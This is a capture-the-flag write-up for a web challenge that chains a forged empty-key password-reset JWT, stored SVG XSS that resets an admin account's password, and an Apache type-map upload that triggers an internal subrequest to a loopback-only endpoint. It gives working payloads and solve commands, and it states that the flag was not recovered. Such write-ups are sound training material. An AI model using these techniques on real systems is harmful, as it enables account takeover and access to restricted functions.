# Signetry

## Category
Web

## Summary
Signetry is a Go/React gateway in front of a Java DL4J model registry.  The confirmed path is an authentication and browser chain: QOR password reset tokens are signed with an empty HS256 key, giving the maintainer account; the maintainer can submit an appeal containing SVG event-handler XSS; an Apache `.var` type-map upload turns a request for `/uploads/dispatch.var` into a subrequest for the loopback-only `/internal/dispatch`, causing the warden bot to visit `/admin`; the XSS runs as the warden and resets the curator account password.

## Steps
1. Forge a QOR reset JWT for `dms@htb.com` with claims `{"jti":"dms@htb.com","exp":...}` and HMAC-SHA256 key `b""`.
2. `POST /auth/password/update` to set the maintainer password.
3. Login as `dms@htb.com`.
4. Submit an appeal with SVG XSS:
   ```html
   <svg><animate begin="0s" onbegin="fetch('/admin/credential/reset',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({uid:'conservator@htb.com',new_password:'CuratorPwned!'})})"></animate></svg>
   ```
5. Upload an Apache type-map as `dispatch.var`:
   ```text
   URI: /internal/dispatch
   Content-Type: application/json

   ```
6. Request `/uploads/dispatch.var` with `Accept: application/json`.  Apache makes an internal subrequest, bypassing the rewrite block because `IS_SUBREQ=true`.
7. Wait for the warden bot to process `/admin`; then login as `conservator@htb.com` using the password from the XSS payload.
8. A finalized solve still needs a malicious DL4J model payload.  The useful code facts are:
   - Go `Seal` only verifies ZIP entry names (`configuration.json`, `coefficients.bin`).
   - Java `DL4JModelValidator` validates with `ZipFile` and does not inspect coefficients.
   - Java `ModelSerializer.restoreMultiLayerNetwork` later reads with `ZipInputStream`, so duplicate-entry parser differences are likely the intended final primitive.

## Reproduce
```bash
python3 solve.py --target http://<host>:<port> --wait 120

# If a final malicious DL4J model zip is available:
python3 solve.py --target http://<host>:<port> --model ./malicious.zip
```

## Flag
Not fully recovered in this workspace.  Confirmed chain reaches curator privileges; final DL4J model-to-flag payload remains outstanding.
